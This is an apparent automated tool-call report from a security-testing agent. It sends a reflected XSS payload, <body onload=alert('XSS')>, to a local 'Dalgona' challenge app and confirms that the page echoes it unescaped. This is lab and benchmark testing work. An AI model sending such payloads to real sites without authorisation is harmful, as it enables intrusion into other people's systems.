# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-2
- **Identifier**: verify_body_onload_reflection
- **Call ID**: 3Io8phKGcxjXRe3IlXempUJMFjz

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: body onload
method: GET
query-params: name=<body onload=alert('XSS')>
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32824/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32824/page)
[info] request packet (220 bytes):
GET /page?name=%3Cbody+onload%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32824
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32824 is open
[info] dns: 205ns, connect: 170.947µs, server: 198.537478ms, total: 199.975147ms
[info] response: HTTP/1.0 200 OK (body size: 934)
[info] response packet [size:1089] saved to /home/djx/yakit-projects/temp/http-response-1601538322.txt
[info] response packet (1089 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 07:15:46 GMT
Content-Length: 934


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss22.css">
            <title>Dalgona - Star</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <body onload=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: body onload
[info] keyword match:
  21 |                     
  22 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  23 |                     <input type=text name=name placeholder="Enter your name...">
  24 >                     <body onload=alert('XSS')>
                             ^~~~~~~~~~~~            
  25 |                 </form>
  26 |             </div>
  27 |         </div>

``````````

## STDERR

(empty)
